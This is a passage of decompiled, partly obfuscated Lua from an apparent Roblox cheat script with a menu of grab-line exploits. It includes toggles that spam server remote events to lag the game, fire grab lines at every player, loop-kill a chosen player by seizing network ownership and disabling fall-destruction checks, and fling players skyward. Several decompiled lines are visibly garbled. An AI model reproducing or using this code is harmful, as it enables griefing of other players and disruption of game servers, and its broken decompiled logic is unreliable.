                    
                    mkGroupBillboard(h, v1, #v9.group + 1);
                    
                    return;
                else
                    
                end; 
            end;
            
            return; 
        end;
        updateGroupDropdown = function(...)
            r165 = {};
            
            for e = 1, #compiledGroups do
                table.insert(r165, "Group " .. e); 
            end;
            
            if #r165 == 0 then
                r165 = {
                    "No groups"
                };
                selectedGroupIndex = 1;
            else
                
                selectedGroupIndex = math.clamp(selectedGroupIndex, 1, #compiledGroups);
            end;
            
            pcall(function(...)
                d = GroupDropdown;
                
                if d then
                    d = GroupDropdown;
                    
                    d.Refresh(d, r165);
                    
                    d = GroupDropdown;
                    v2 = r15;
                    
                    d.Set(d, {
                        "Group " .. selectedGroupIndex
                    });
                end;
                
                return; 
            end);
            
            return; 
        end;
        compileGroup = function(...)
            if #anchoredParts == 0 then
                return;
            end;
            
            for h = #anchoredParts, 1, -1 do
                v9 = anchoredParts[h];
                P = compiledGroups;
                P = ("compiledGroups")[1];
                
                for R, X in ipairs(P) do
                    f = "\xc5\xdd\xd6\xbdw\xec\xbf\xc7z\x05\xff";
                    H = R;
                    
                    if X[r16[r15(f, 21953566369774)]] == v9 then
                        v4 = true;
                    else
                        f = "group";
                        b = X[f];
                        t = f[3];
                        
                        for t, b in f[1], ipairs(b) do
                            N = t;
                            
                            if b.part == v9 then
                                v4 = true;
                            else
                                
                            end; 
                        end;
                        
                        if false then
                            
                        else
                            
                        end;
                    end; 
                end;
                
                if false then
                    table.remove(anchoredParts, h);
                end; 
            end;
            
            if #anchoredParts == 0 then
                return;
            end;
            
            e = {};
            
            for v2, v4 in ipairs(anchoredParts) do
                v9 = v2;
                
                if v4 then
                    j = v4.Parent;
                end;
                
                if v4 then
                    if not r166 then
                        r166 = v4;
                    else
                        table.insert(e, v4);
                    end;
                end; 
            end;
            
            if not r166 then
                table.clear(anchoredParts);
                
                return;
            end;
            
            anchoredParts = {
                r166
            };
            v4 = j[3];
            
            for v4, j in j[1], ipairs(e) do
                u = v4;
                
                table.insert(anchoredParts, j); 
            end;
            
            r166.Anchored = false;
            
            v2 = r166;
            
            if v2.FindFirstChild(v2, "BodyPosition") then
                v2 = r166.BodyPosition;
                
                v2.Destroy(v2);
            end;
            
            X = 22597641824538;
            v2 = r166;
            
            if v2.FindFirstChild(v2, r16[r15("\xe5!\xde\x00\xc0\xb1\xccz", X)]) then
                v2 = r166.BodyGyro;
                
                v2.Destroy(v2);
            end;
            
            v9 = getHighlight(r166);
            
            if not v9 then
                X = r166.Parent;
                d = d;
                
                if X then
                    j = r166.Parent;
                end;
                
                d = d;
                d = d;
                
                createHighlight(X and X.IsA(X, "Model") or r166);
            end;
            
            v9.OutlineColor = Color3.new(0, 1, 0);
            
            v2 = {};
            X = anchoredParts;
            
            for H, X in ("anchoredParts")[1], ipairs(X) do
                v4 = H;
                d = ipairs;
                
                if X ~= r166 and X then
                    Y = "n\xab0{\x84";
                    
                    v15 = FindFirstAncestorOfType(X, r16[r15(Y, 29029978961102)]);
                    
                    if v15 then
                        N = v15 ~= workspace;
                    end;
                    
                    d = v15;
                    
                    if v15 then
                        Y = v15.GetDescendants;
                        v14 = {
                            Y(v15)
                        };
                        b = Y[3];
                        t = Y[2];
                        
                        for b, v14 in ipairs(k(v14)) do
                            N = b;
                            
                            if v14.IsA(v14, "BasePart") then
                                v14.CanCollide = false;
                            end; 
                        end;
                    else
                        X.CanCollide = false;
                    end;
                    
                    Y = r166.CFrame;
                    
                    table.insert(v2, {
                        ["part"] = X,
                        ["offset"] = Y.ToObjectSpace(Y, X.CFrame)
                    });
                end; 
            end;
            
            v4 = #compiledGroups + 1;
            
            table.insert(compiledGroups, {
                ["primaryPart"] = r166,
                ["group"] = v2,
                ["wasAnchored"] = r166.Anchored,
                ["groupId"] = v4
            });
            
            R = r166;
            P = R.GetPropertyChangedSignal(R, "CFrame");
            
            table.insert(compileConnections, P.Connect(P, function(...)
                updateBodyMovers(r166);
                
                return; 
            end));
            
            P = B[v2].Heartbeat;
            v12 = r15;
            
            table.insert(renderSteppedConnections, P.Connect(P, function(...)
                updateBodyMovers(r166);
                
                return; 
            end));
            
            v15 = v12[3];
            
            for v15, v12 in v12[1], ipairs(v2) do
                P = v15;
                r167 = v12;
                d = ipairs;
                
                if r167.part and r167.part.Parent then
                    b = b;
                    p = "Parent";
                    t = r167.part[p] and p.IsA(p, "Model") and nil;
                    d = b;
                    d = b;
                    b = r167.part.DescendantAdded;
                    
                    table.insert(compileConnections, b.Connect(b, function(arg1_110, ...)
                        onPartOwnerChanged(arg1_110, r167.part);
                        
                        return; 
                    end));
                end; 
            end;
            
            mkGroupBillboard(r166, v4, #v2 + 1);
            
            table.clear(anchoredParts);
            
            r47(anchoredConnections);
            
            selectedGroupIndex = #compiledGroups;
            
            updateGroupDropdown();
            
            return; 
        end;
        deleteSelectedGroup = function(...)
            if #compiledGroups == 0 or (not selectedGroupIndex or selectedGroupIndex > #compiledGroups) then
                return;
            end;
            
            h = compiledGroups[selectedGroupIndex];
            
            j = r15("hc>\xcdF", 3970739521337);
            v2 = r16[j];
            u = h[v2];
            v1 = v2[3];
            u = v2[1];
            
            for v1, v9 in u, ipairs(u) do
                v2 = v1;
                j = v9.part;
                v4 = j;
                
                if j then
                    
                    pcDistance = math.clamp(pcDistance - 1, 3, 30);
                    d = extendGrabLineRemoteEvent;
                    
                    d.FireServer(d, pcDistance);
                    
                    break;
                end; 
            end;
            
            if h.primaryPart and h.primaryPart.Parent then
                d = h.primaryPart;
                
                if d.FindFirstChild(d, "BodyPosition") then
                    d = h.primaryPart.BodyPosition;
                    
                    d.Destroy(d);
                end;
                
                d = h.primaryPart;
                
                if d.FindFirstChild(d, "BodyGyro") then
                    d = h.primaryPart.BodyGyro;
                    
                    d.Destroy(d);
                end;
                
                h.primaryPart.CanCollide = true;
                
                e = getHighlight(h.primaryPart);
                
                if e then
                    e.Destroy(e);
                end;
                
                if h.wasAnchored then
                    h.primaryPart.Anchored = true;
                end;
            end;
            
            rmGroupBillboard(h.groupId);
            
            table.remove(compiledGroups, selectedGroupIndex);
            
            for u, v9 in ("compiledGroups")[1], ipairs(compiledGroups) do
                v9.groupId = u; 
            end;
            
            if #compiledGroups > 0 then
                
                selectedGroupIndex = math.min(selectedGroupIndex, #compiledGroups);
            else
                selectedGroupIndex = 1;
            end;
            
            updateGroupDropdown();
            
            return; 
        end;
        cleanupCompiledGroups = function(...)
            v1 = compiledGroups;
            v1 = ("compiledGroups")[1];
            
            for e, v2 in v1, ipairs(v1) do
                P = "group";
                j = P[3];
                
                for j, P in P[1], ipairs(v2[P]) do
                    R = j;
                    
                    if P.part and P.part.Parent then
                        d = P.part;
                        
                        if d.FindFirstChild(d, "BodyPosition") then
                            d = P.part.BodyPosition;
                            
                            d.Destroy(d);
                        end;
                        
                        d = P.part;
                        
                        if d.FindFirstChild(d, "BodyGyro") then
                            d = P.part.BodyGyro;
                            
                            d.Destroy(d);
                        end;
                        
                        P.part.CanCollide = true;
                        
                        H = getHighlight(P.part);
                        
                        if H then
                            H.Destroy(H);
                        end;
                    end; 
                end;
                
                if v2.primaryPart and v2.primaryPart.Parent then
                    d = v2.primaryPart;
                    
                    if d.FindFirstChild(d, "BodyPosition") then
                        d = v2.primaryPart.BodyPosition;
                        
                        d.Destroy(d);
                    end;
                    
                    d = v2.primaryPart;
                    
                    if d.FindFirstChild(d, "BodyGyro") then
                        d = v2.primaryPart.BodyGyro;
                        
                        d.Destroy(d);
                    end;
                    
                    v2.primaryPart.CanCollide = true;
                    
                    v9 = getHighlight(v2.primaryPart);
                    
                    if v9 then
                        v9.Destroy(v9);
                    end;
                    
                    if v2.wasAnchored then
                        v2.primaryPart.Anchored = true;
                    end;
                end;
                
                rmGroupBillboard(e); 
            end;
            
            r47(compileConnections);
            r47(renderSteppedConnections);
            
            table.clear(compiledGroups);
            
            groupBillboardGuis = {};
            partHighlights = {};
            selectedGroupIndex = 1;
            
            updateGroupDropdown();
            
            return; 
        end;
        vm44 = GrabLinesTab;
        
        vm44.CreateSection(vm44, "Anchor");
        
        vm44 = GrabLinesTab;
        
        vm44.CreateToggle(vm44, {
            ["Name"] = "Anchor Grab\t <font face=\"GothamBlack\" color=\"rgb(255,40,40)\">FREEZE</font>\t\t<font face=\"GothamBlack\" color=\"rgb(255, 255, 255)\">(OBJECT)</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "AnchorGrab",
            ["Callback"] = function(arg1_111, ...)
                if arg1_111 then
                    
                    r168 = coroutine.create(anchorGrab);
                    
                    coroutine.resume(r168);
                else
                    if r168 then
                        coroutine.close(r168);
                    end;
                    
                    return;
                end; 
            end
        });
        
        vm44 = GrabLinesTab;
        
        vm44.CreateButton(vm44, {
            ["Name"] = "Unanchor Parts\t<font face=\"GothamBlack\" color=\"rgb(255,90,0)\">UNFREEZE</font>",
            ["Callback"] = cleanupAnchoredParts
        });
        
        vm44 = GrabLinesTab;
        
        vm44.CreateSection(vm44, "Groups");
        
        vm44 = GrabLinesTab;
        
        vm44.CreateButton(vm44, {
            ["Name"] = "Compile Parts\t  <font face=\"GothamBlack\" color=\"rgb(155,0,255)\">ASSEMBLE</font>",
            ["Callback"] = compileGroup
        });
        
        vm44 = GrabLinesTab;
        GroupDropdown = vm44.CreateDropdown(vm44, {
            ["Name"] = "Select Group\t<font face=\"GothamBlack\" color=\"rgb(255,0,130)\">PICK</font>",
            ["Options"] = {
                "No groups"
            },
            ["CurrentOption"] = {
                "No groups"
            },
            ["Flag"] = "SelectedGroup",
            ["Callback"] = function(arg1_112, ...)
                for e = 1, #compiledGroups do
                    d = "Group " .. e == arg1_112[1];
                    
                    if d then
                        d = e;
                        selectedGroupIndex = d;
                        
                        return;
                    else
                        
                    end; 
                end;
                
                return; 
            end
        });
        vm44 = GrabLinesTab;
        
        vm44.CreateButton(vm44, {
            ["Name"] = "Delete Selected Group\t <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">REMOVE</font>",
            ["Callback"] = deleteSelectedGroup
        });
        
        vm44 = GrabLinesTab;
        
        vm44.CreateButton(vm44, {
            ["Name"] = "Delete All Group\t  <font face=\"GothamBlack\" color=\"rgb(180,0,20)\">DELETE</font>",
            ["Callback"] = cleanupCompiledGroups
        });
        
        vm44 = GrabLinesTab;
        
        vm44.CreateLabel(vm44, "Line", "pencil");
        
        vm44 = GrabLinesTab;
        
        vm44.CreateToggle(vm44, {
            ["Name"] = "Extend Line (Mobile)  <font face=\"GothamBlack\" color=\"rgb(255, 255, 255)\">(PLAYER & OBJECT)</font>    <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>\t<font face=\"GothamBlack\" color=\"rgb(35,60,79)\">STRETCH</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "ExtendLineMobile",
            ["Callback"] = function(arg1_113, ...)
                h = arg1_113;
                r145 = h;
                
                if h then
                    if not r147 then
                        UI();
                    end;
                    
                    Hide(r38);
                    
                    camera.CameraSubject = humanoid;
                    camera.CameraType = Enum.CameraType.Custom;
                else
                    Reset();
                end;
                
                return; 
            end
        });
        
        r169 = {
            ["d"] = 11,
            ["inc"] = 7,
            ["on"] = false,
            ["i"] = nil,
            ["c"] = nil
        };
        
        local function r170(...)
            if r169.i then
                d = r169.i;
                
                d.Disconnect(d);
                
                r169.i = nil;
            end;
            
            if r169.c then
                d = r169.c;
                
                d.Disconnect(d);
                
                r169.c = nil;
            end;
            
            r169.d = 11;
            
            return; 
        end;
        
        local function r171(...)
            r172 = Workspace.CurrentCamera;
            e = r35.InputChanged;
            
            r169.i = e.Connect(e, function(arg1_114, ...)
                h = arg1_114;
                u = r16;
                
                if not r169.on then
                    return;
                end;
                
                if h.UserInputType == Enum.UserInputType.MouseWheel then
                    if r169.d < 11 then
                        r169.d = 11;
                    end;
                    
                    g = h.Position.Z;
                    d = g > 0;
                    
                    if d then
                        d = r169;
                        g = "d";
                        
                        d[g] = d[g] + r169.inc;
                    else
                        u = h.Position.Z;
                        v1 = u < 0;
                        
                        if v1 then
                            v1 = r169;
                            u = "d";
                            
                            v1[u] = v1[u] - r169.inc;
                        end;
                    end;
                end;
                
                return; 
            end);
            
            e = workspace.ChildAdded;
            r169.c = e.Connect(e, function(arg1_115, ...)
                r173 = arg1_115;
                u = r169;
                v2 = "on";
                
                if not u[v2] or (r173.Name ~= "GrabParts" or not v2.IsA(v2, "Model")) then
                    return;
                end;
                
                task.wait(.2);
                
                if not r173.Parent then
                    return;
                end;
                
                d = r173;
                
                e = d.FindFirstChild(d, "DragPart");
                
                if not e then
                    return;
                end;
                
                r174 = e.Clone(e);
                
                r174.Name = "DragPart_scroll";
                
                d = r174;
                v2 = r174;
                u = d.FindFirstChild(d, "DragAttach");
                v9 = v2.FindFirstChild(v2, "AlignPosition");
                g = r15;
                
                if v9 then
                    
                    g = d.FindFirstChild(d, "DragAttach");
                end;
                
                if g then
                    
                    v2 = d.FindFirstChild(d, "DragAttach");
                    
                    r174.AlignPosition.Attachment1 = v2;
                end;
                
                r174.Parent = r173;
                r169.d = (r174.Position - r172.CFrame.Position).Magnitude;
                
                d = r174;
                
                if d.FindFirstChild(d, "AlignOrientation") then
                    r174.AlignOrientation.Enabled = false;
                end;
                
                if e.FindFirstChild(e, "AlignPosition") then
                    e.AlignPosition.Enabled = false;
                end;
                
                task.spawn(function(...)
                    v2 = r15;
                    h = r173.Parent;
                    g = r169.on;
                    
                    while not h do
                        if g then
                            r174.Position = r172.CFrame.Position + r172.CFrame.LookVector * r169.d;
                            
                            d = r25.RenderStepped;
                            
                            d.Wait(d);
                        end;
                        
                        d = r174;
                        
                        if d then
                            d = r174;
                            
                            d.Destroy(d);
                            
                            break;
                        end;
                        
                        r169.d = 11;
                        
                        return; 
                    end;
                    
                    g = r169.on; 
                end);
                
                return; 
            end);
            
            return; 
        end;
        
        vm129 = GrabLinesTab;
        
        vm129.CreateToggle(vm129, {
            ["Name"] = "Extend Line (PC)  <font face=\"GothamBlack\" color=\"rgb(255, 255, 255)\">(PLAYER & OBJECT)</font>    <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>   <font face=\"GothamBlack\" color=\"rgb(255,60,0)\">STRETCH</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "extendLineToggleFlag",
            ["Callback"] = function(arg1_116, ...)
                h = arg1_116;
                
                r169.on = h;
                
                if h then
                    r171();
                else
                    r170();
                end;
                
                return; 
            end
        });
        
        vm129 = GrabLinesTab;
        
        vm129.CreateInput(vm129, {
            ["Name"] = "Scroll Force",
            ["CurrentValue"] = tostring(r169.inc),
            ["PlaceholderText"] = "Default: 7",
            ["RemoveTextAfterFocusLost"] = false,
            ["Flag"] = "extendLineInputFlag",
            ["Callback"] = function(arg1_117, ...)
                
                e = tonumber(arg1_117);
                
                if e then
                    v1 = "inc";
                    
                    r169.inc = v1;
                end;
                
                return; 
            end
        });
        
        vm129 = GrabLinesTab;
        
        vm129.CreateSection(vm129, "Others Lines");
        
        vm129 = GrabLinesTab;
        
        vm129.CreateToggle(vm129, {
            ["Name"] = "Invisble Line\t<font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "InvisbleLine",
            ["Callback"] = function(arg1_118, ...)
                invisline = arg1_118;
                
                while invisline do
                    g = CreateGrabLine;
                    
                    g.FireServer(g);
                    task.wait(); 
                end;
                
                return; 
            end
        });
        
        vm129 = GrabLinesTab;
        
        vm129.CreateToggle(vm129, {
            ["Name"] = "Crazy Line\t <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "CrazyLine",
            ["Callback"] = function(arg1_119, ...)
                crazyline = arg1_119;
                
                while crazyline do
                    v2 = game;
                    
                    v9 = v2.GetService(v2, "Players");
                    u = v9[3];
                    
                    for u, v9 in v9[1], ipairs(v9.GetPlayers(v9)) do
                        v2 = u;
                        
                        if v9.Character then
                            
                            j = v4.FindFirstChild(v4, "Head");
                            
                            if j then
                                g = CreateGrabLine;
                            end;
                            
                            d = h;
                            
                            if j then
                                g = CreateGrabLine;
                                
                                g.FireServer(g, j, j.CFrame);
                                task.wait();
                            end;
                        end; 
                    end; 
                end;
                
                return; 
            end
        });
        
        vm129 = GrabLinesTab;
        
        vm129.CreateToggle(vm129, {
            ["Name"] = "Spinning <font face=\"GothamBlack\" color=\"rgb(255,0,0)\">R</font><font face=\"GothamBlack\" color=\"rgb(255,127,0)\">A</font><font face=\"GothamBlack\" color=\"rgb(255,255,0)\">I</font><font face=\"GothamBlack\" color=\"rgb(0,255,0)\">N</font><font face=\"GothamBlack\" color=\"rgb(0,255,255)\">B</font><font face=\"GothamBlack\" color=\"rgb(0,0,255)\">O</font><font face=\"GothamBlack\" color=\"rgb(255,0,255)\">W</font> Line   <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "SpinningRainbowLine",
            ["Callback"] = function(arg1_120, ...)
                d = arg1_120;
                spinningLine = d;
                
                if spinningLine then
                    g = game;
                    g = game;
                    
                    g.GetService(g, "ReplicatedStorage");
                    
                    g = game;
                    
                    g.GetService(g, "RunService");
                    
                    v2 = g.GetService(g, "Players").LocalPlayer;
                    v9 = h;
                    v4 = v2.Character;
                    g = v4;
                    
                    if v4 then
                        d = v9;
                        r175 = v4.WaitForChild(v4, "Torso", 5) or v4.WaitForChild(v4, "UpperTorso", 5);
                        
                        if not r175 then
                            return;
                        end;
                        
                        j = v1.WaitForChild(v1, "GrabEvents");
                        r176 = j.WaitForChild(j, "CreateGrabLine");
                        r177 = j.WaitForChild(j, "ExtendGrabLine");
                        H = v1.WaitForChild(v1, "DataEvents");
                        r178 = H.WaitForChild(H, "UpdateLineColorsEvent");
                        r179 = 10;
                        r180 = 2;
                        r181 = math.huge;
                        r182 = 0;
                        r183 = 0;
                        r184 = 0;
                        r185 = r175.Position;
                        
                        local function r186(arg1_121, ...)
                            g = tick() * .2 + arg1_121;
                            
                            return Color3.fromHSV(g % 1, 1, 1); 
                        end;
                        
                        g = g.GetService(g, "RunService").Heartbeat;
                        
                        rainbowConnection = g.Connect(g, function(arg1_122, ...)
                            h = arg1_122;
                            
                            if not spinningLine then
                                d = rainbowConnection;
                                
                                if d then
                                    d = rainbowConnection;
                                    
                                    d.Disconnect(d);
                                end;
                                
                                return;
                            end;
                            
                            r184 = (r184 + 2 * math.pi / r180 * h) % (2 * math.pi);
                            e = r179 + math.sin(tick() * r183) * r182;
                            g = r185;
                            
                            r185 = g.Lerp(g, r175.Position + Vector3.new(math.cos(r184) * e, math.sin(tick() * 2) * 1.5, math.sin(r184) * e), math.clamp(h * r181, 0, 1));
                            g = r176;
                            
                            g.FireServer(g, r175, CFrame.new((r185 - r175.Position) * -1));
                            
                            g = r177;
                            
                            g.FireServer(g, 0);
                            
                            g = r178;
                            
                            g.FireServer(g, ColorSequence.new({
                                ColorSequenceKeypoint.new(0, r186(0)),
                                ColorSequenceKeypoint.new(1, r186(0.5))
                            }), r186(0), r186(0.125), r186(0.25), r186(0.375), r186(0.5), r186(0.625), r186(0.75), r186(0.875), r186(0), r186(0));
                            
                            return; 
                        end);
                        
                        return;
                    else
                        v4 = v2.CharacterAdded;
                        
                        g = v4.Wait(v4);
                    end;
                else
                    g = rainbowConnection;
                    
                    if g then
                        g = rainbowConnection;
                        
                        g.Disconnect(g);
                    end;
                end; 
            end
        });
        
        vm129 = GrabLinesTab;
        
        vm129.CreateLabel(vm129, "Others Lines : You can't see it, but other players can.", Color3.fromRGB(255, 255, 255), false);
        
        vm129 = GrabLinesTab;
        
        vm129.CreateSection(vm129, "Lag");
        
        r187 = false;
        r188 = 10;
        lagF = function(...)
            while r187 do
                h = r26.Character;
                g = h;
                
                if h then
                    h = "CreateGrabLine";
                    
                    h.WaitForChild(h, "HumanoidRootPart");
                    h.WaitForChild(h, "Humanoid");
                    
                    if CreateGrabLine then
                        for u = 0, r188 do
                            j = u;
                            H = r24;
                            H = "ipairs";
                            
                            for P, N in ipairs(H.GetPlayers(H)) do
                                X = P;
                                v12 = N ~= r26;
                                
                                if v12 and N.Character then
                                    v12 = N.Character;
                                    v15 = v12.FindFirstChild(v12, "Torso") or v12.FindFirstChild(v12, "HumanoidRootPart");
                                    
                                    if v15 then
                                        d = CreateGrabLine;
                                        
                                        d.FireServer(d, v15, v15.CFrame);
                                    end;
                                end; 
                            end; 
                        end;
                    end;
                    
                    task.wait(1);
                else
                    h = r26.CharacterAdded;
                    
                    g = h.Wait(h);
                end; 
            end;
            
            return; 
        end;
        vm75 = GrabLinesTab;
        
        vm75.CreateToggle(vm75, {
            ["Name"] = "Lag\t  <font face=\"GothamBlack\" color=\"rgb(7,255,0)\">GRAB</font>   <font face=\"GothamBlack\" color=\"rgb(39,245,218)\">PREMIUM</font>",
            ["CurrentValue"] = false,
            ["Flag"] = "LagToggle",
            ["Callback"] = function(arg1_123, ...)
                h = arg1_123;
                r187 = h;
                
                if h then
                    task.spawn(lagF);
                end;
                
                return; 
            end
        });
        
        vm75 = GrabLinesTab;
        
        vm75.CreateInput(vm75, {
            ["Name"] = "Lag Intensity",
            ["CurrentValue"] = tostring(r188),
            ["PlaceholderText"] = "Enter number of lines",
            ["RemoveTextAfterFocusLost"] = false,
            ["Flag"] = "LinesInput",
            ["Callback"] = function(arg1_124, ...)
                d = tonumber;
                
                e = d(arg1_124);
                
                if e then
                    g = e > 0;
                end;
                
                if e then
                    d = e;
                    r188 = d;
                end;
                
                return; 
            end
        });
        
        vm48 = false;
        vm10 = false;
        r192 = false;
        r193 = Vector3.new(6, -18.5, 0);
        DisableCollisions = function(arg1_125, ...)
            h = arg1_125;
            v2 = h.GetDescendants;
            u = {
                v2(h)
            };
            e = v2[2];
            v1 = v2[3];
            
            for v1, v9 in ipairs(k("ipairs")) do
                v2 = v1;
                
                if v9.IsA(v9, "BasePart") then
                    v9.CanCollide = false;
                end; 
            end;
            
            return; 
        end;
        setNoCollideChar = function(arg1_126, ...)
            h = arg1_126;
            v2 = h.GetDescendants;
            u = {
                v2(h)
            };
            v1 = v2[3];
            u = v2[1];
            
            for v1, v9 in u, ipairs(k(u)) do
                v2 = v1;
                
                if v9.IsA(v9, "BasePart") then
                    v9.CanCollide = false;
                end; 
            end;
            
            return; 
        end;
        isTooHigh = function(arg1_127, ...)
            d = arg1_127.Character;
            g = d;
            v1 = g and d.FindFirstChild(d, "HumanoidRootPart");
            u = not v1;
            
            if u then
                return u;
            else
                g = v1.Position.Y > 100000;
            end; 
        end;
        
        local function r194(...)
            h = r26.Character;
            
            if h then
                
                e = h.FindFirstChildOfClass(h, "Humanoid");
                
                if e then
                    g = e.SeatPart;
                end;
                
                if e then
                    v1 = e.SeatPart.Parent;
                    
                    if v1 then
                        g = v1.Name == "CreatureBlobman";
                    end;
                    
                    if v1 then
                        return v1;
                    end;
                end;
            end;
            
            d = Workspace;
            
            e = d.FindFirstChild(d, r26.Name .. "SpawnedInToys");
            
            if e then
                
                v1 = e.FindFirstChild(e, "CreatureBlobman");
                
                if v1 then
                    return v1;
                end;
            end;
            
            return nil; 
        end;
        
        local function r195(...)
            h = r26.Character;
            
            if not h then
                return false;
            end;
            
            return h.FindFirstChild(h, "HumanoidRootPart") ~= nil; 
        end;
        
        local function r196(...)
            if not r195() then
                return;
            end;
            
            h = r26.Character.HumanoidRootPart;
            r197 = h.CFrame * CFrame.new(0, -8, 8);
            
            task.spawn(function(...)
                pcall(function(...)
                    h = r37;
                    v1 = r16;
                    d = h.MenuToys.SpawnToyRemoteFunction;
                    
                    d.InvokeServer(d, "CreatureBlobman", r197, Vector3.new(0, 177.22, 0));
                    
                    return; 
                end);
                
                return; 
            end);
            
            return; 
        end;
        
        local function r198(...)
            
            h = r194();
            
            if h then
                return h;
            end;
            
            r196();
            
            for e = 1, 30 do
                v9 = e;
                
                task.wait(.1);
                
                h = r194();
                
                if h then
                    return h;
                else
                    
                end; 
            end;
            
            return nil; 
        end;
        
        r199 = {};
        
        r199.__index = r199;
        r199.new = function(...)
            return setmetatable({}, r199); 
        end;
        r199.attach = function(arg1_128, arg2_128, ...)
            h = arg1_128;
            
            h.detach(h);
            v1 = Instance.new("Part");
            
            v1.Name = "CameraAnchor";
            v1.Size = Vector3.new(.2, .2, .2);
            v1.Transparency = 1;
            v1.Anchored = true;
            v1.CanCollide = false;
            v1.CFrame = arg2_128;
            v1.Parent = Workspace;
            h.part = v1;
            
            u = Workspace.CurrentCamera;
            
            u.CameraType = Enum.CameraType.Custom;
            u.CameraSubject = v1;
            
            return; 
        end;
        r199.detach = function(arg1_129, ...)
            h = arg1_129;
            
            if h.part then
                d = h.part;
                
                d.Destroy(d);
                
                h.part = nil;
            end;
            
            e = Workspace.CurrentCamera;
            v1 = r26.Character;
            
            if v1 then
                
                g = v1.FindFirstChild(v1, "Humanoid");
            end;
            
            if v1 then
                e.CameraSubject = v1.Humanoid;
            else
                e.CameraType = Enum.CameraType.Custom;
                e.CameraSubject = e;
            end;
            
            return; 
        end;
        
        r200 = r199.new();
        saveOriginalPosAttr = function(...)
            d = r26.Character;
            e = d and d.FindFirstChild(d, "HumanoidRootPart");
            
            if e then
                d.SetAttribute(d, "OriginalPosition", e.GetPivot(e));
            end;
            
            return; 
        end;
        getOriginalPosAttr = function(...)
            d = r26.Character;
            
            if d then
                
                e = d.GetAttribute(d, "OriginalPosition");
            end;
            
            d = d;
            
            return d or nil; 
        end;
        initCharAttrs = function(...)
            h = r26.Character;
            
            if h then
                
                g = h.FindFirstChild(h, "HumanoidRootPart");
            end;
            
            if h then
                e = h.HumanoidRootPart;
                
                h.SetAttribute(h, "OriginalPosition", e.GetPivot(e));
                h.SetAttribute(h, "SavingOriginalPos", false);
            end;
            
            return; 
        end;
        scheduleReturnHome = function(...)
            
            r201 = getOriginalPosAttr();
            
            if not r201 then
                return;
            end;
            
            d = r25.Heartbeat;
            
            r202 = d.Connect(d, function(...)
                v1 = r15;
                d = r26.Character;
                h = r200;
                e = h and d.FindFirstChild(d, "HumanoidRootPart");
                
                if e then
                    e.PivotTo(e, r201);
                    
                    if getgenv().originalFallenHeight then
                        Workspace.FallenPartsDestroyHeight = getgenv().originalFallenHeight;
                    end;
                    
                    h.SetAttribute(h, "SavingOriginalPos", false);
                end;
                
                d = r200;
                
                d.detach(d);
                
                d = r202;
                
                d.Disconnect(d);
                
                return; 
            end);
            
            return; 
        end;
        modifyTarget = function(arg1_130, arg2_130, arg3_130, ...)
            e = arg2_130;
            h = arg1_130;
            
            if h then
                v2 = arg2_130;
            end;
            
            u = not h;
            d = d;
            
            if u or e.Health <= 0 then
                return;
            end;
            
            if arg3_130 then
                d = r198;
                
                u = d();
                
                if u then
                    
                    g = u.FindFirstChild(u, "BlobmanSeatAndOwnerScript");
                end;
                
                if u then
                    d = u.BlobmanSeatAndOwnerScript;
                    
                    if d.FindFirstChild(d, "CreatureDrop") then
                        j = e.Parent;
                        j = {
                            ipairs(j.GetDescendants(j))
                        };
                        v4 = j[3];
                        v9 = j[2];
                        
                        j = ipairs(j.GetDescendants(j));
                    end;
                end;
            end; 
        end;
        performKill = function(...)
            if not r189 then
                return;
            end;
            
            d = r24;
            
            h = d.FindFirstChild(d, r189);
            e = h and h.Character;
            v1 = e and e.FindFirstChild(e, "HumanoidRootPart");
            u = e and e.FindFirstChild(e, "Humanoid");
            v2 = e and e.FindFirstChild(e, "Head");
            v9 = isTooHigh;
            
            if h then
                v4 = e and e.FindFirstChild(e, "HumanoidRootPart");
                g = v4 and d;
                d = d;
            end;
            
            d = v9;
            
            if not h then
                return;
            end;
            
            if isTooHigh(h) then
                return;
            end;
            
            if h.FindFirstChild(h, "InPlot") and h.InPlot.Value then
                return;
            end;
            
            if u.GetState(u) == Enum.HumanoidStateType.Dead then
                return;
            end;
            
            d = r26.Character;
            
            if d then
                
                g = d.FindFirstChild(d, "HumanoidRootPart");
            end;
            
            j = not v9;
            
            if d then
                g = v9;
            end;
            
            d = j;
            
            if not v9 then
                return;
            end;
            
            if not d.GetAttribute(d, "SavingOriginalPos") then
                saveOriginalPosAttr();
            end;
            
            d.SetAttribute(d, "SavingOriginalPos", true);
            
            getgenv().originalFallenHeight = Workspace.FallenPartsDestroyHeight;
            Workspace.FallenPartsDestroyHeight = 0 / 0;
            
            d = getOriginalPosAttr;
            
            j = d();
            
            if j then
                d = r200;
                
                d.attach(d, j);
            end;
            
            v9.PivotTo(v9, CFrame.new(v1.Position + r193));
            
            setNoCollideChar(e);
            
            d = SetNetworkOwner;
            
            d.FireServer(d, v1, v1.CFrame);
            task.wait(.05);
            
            d = DestroyGrabLine;
            
            d.FireServer(d, v1);
            task.wait(.05);
            
            if v2.FindFirstChild(v2, "PartOwner") and v2.PartOwner.Value == r26.Name then
                task.wait(.05);
                
                modifyTarget(v1, u, false);
            end;
            
            scheduleReturnHome();
            
            return; 
        end;
        StartLoopKill = function(...)
            d = r190;
            
            if d then
                d = r190;
                
                d.Disconnect(d);
            end;
            
            d = r25.Heartbeat;
            
            r190 = d.Connect(d, performKill);
            
            return; 
        end;
        StopLoopKill = function(...)
            if r190 then
                d = r190;
                
                d.Disconnect(d);
            end;
            
            g = r200;
            
            g.detach(g);
            
            return; 
        end;
        sendToSky = function(arg1_131, arg2_131, ...)
            e = arg2_131;
            
            DisableCollisions(e.Parent);
            
            r203 = Instance.new("BodyVelocity");
            r203.Velocity = Vector3.new(0, 1000000000, 0);
            r203.MaxForce = Vector3.new(math.huge, math.huge, math.huge);
            r203.P = 100000000;
            r203.Parent = arg1_131;
            e.Sit = false;
            e.Jump = true;
            
            task.delay(3, function(...)
                v2 = "\xf5\x18&\x12K\xb0";
